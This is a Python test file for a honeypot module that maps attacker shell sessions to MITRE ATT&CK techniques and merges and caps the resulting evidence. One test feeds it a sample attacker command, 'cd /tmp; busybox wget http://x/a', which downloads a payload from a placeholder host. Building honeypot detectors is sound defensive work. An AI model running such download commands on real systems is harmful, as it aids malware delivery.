from datetime import timedelta

from helpers import T0, make_session

from honeylab.attack import MAX_EVIDENCE, Evidence, Technique, View, tag_session


def test_technique_url():
    assert Technique("T1110.001", "x").url == "https://attack.mitre.org/techniques/T1110/001/"
    assert Technique("T1082", "x").url == "https://attack.mitre.org/techniques/T1082/"


def test_view_splits_each_line_once():
    view = View(make_session(["cd /tmp; busybox wget http://x/a", "uname"]))
    assert [(line.input[:5], cmd.name) for line, cmd in view.simple] == [
        ("cd /t", "cd"),
        ("cd /t", "wget"),
        ("uname", "uname"),
    ]
    assert view.simple is view.simple  # cached


def test_no_evidence_no_tag():
    assert tag_session(make_session(["ls"]), rules=[(Technique("T0", "never"), lambda v: [])]) == []


def test_evidence_is_merged_deduplicated_capped_and_counted():
    t = Technique("T9999", "test")
    ev = [Evidence(T0 + timedelta(seconds=i), "command", f"c{i}") for i in range(8)]
    rules = [(t, lambda v: ev[4:] + ev[:1]), (t, lambda v: ev[:4])]  # two rules, one overlap
    (tag,) = tag_session(make_session(), rules=rules)
    assert tag.total == 8
    assert [e.detail for e in tag.evidence] == [f"c{i}" for i in range(MAX_EVIDENCE)]


def test_tags_sorted_by_technique_id():
    hit = lambda v: [Evidence(T0, "command", "x")]  # noqa: E731
    rules = [(Technique("T2", "b"), hit), (Technique("T1", "a"), hit)]
    assert [t.technique.id for t in tag_session(make_session(), rules=rules)] == ["T1", "T2"]
